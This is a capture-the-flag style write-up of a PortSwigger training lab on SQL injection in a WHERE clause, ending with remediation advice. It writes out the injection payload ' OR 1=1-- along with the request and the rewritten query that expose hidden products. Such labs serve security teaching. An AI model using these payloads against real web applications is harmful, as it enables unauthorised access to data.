# Lab: SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data

**Category:** SQL Injection
**Difficulty:** Apprentice
**Lab link:** [SQL injection vulnerability in WHERE clause allowing retrieval of hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data)

## Overview

The product category filter uses a SQL query that includes a `released = 1` condition. By injecting into the `category` parameter, an attacker can break out of the WHERE clause and return all products including unreleased ones.

## Key Concepts

- **WHERE clause injection:** User input embedded directly into a SQL WHERE clause without sanitisation allows manipulation of the query logic.
- **Comment sequences:** `--` (or `#` on MySQL) comments out the remainder of the query, neutralising any trailing conditions.
- **OR 1=1:** A tautology that always evaluates to true, returning all rows regardless of other conditions.

## Attack Flow

### Step 1 — Identify the injection point

Browse the shop and filter by a category. The URL becomes:
```
GET /filter?category=Gifts
```

The underlying query is:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

### Step 2 — Inject to bypass the released filter

Replace the category value with:
```
' OR 1=1--
```

Full URL:
```
GET /filter?category=' OR 1=1--
```

Resulting query:
```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```

The `--` comments out `AND released = 1`, and `OR 1=1` returns all rows.

### Step 3 — Verify

All products including unreleased ones are displayed — lab solved.

## Remediation

- Use parameterised queries (prepared statements) — never concatenate user input into SQL strings.
- Apply input validation; reject values that don't match expected patterns.
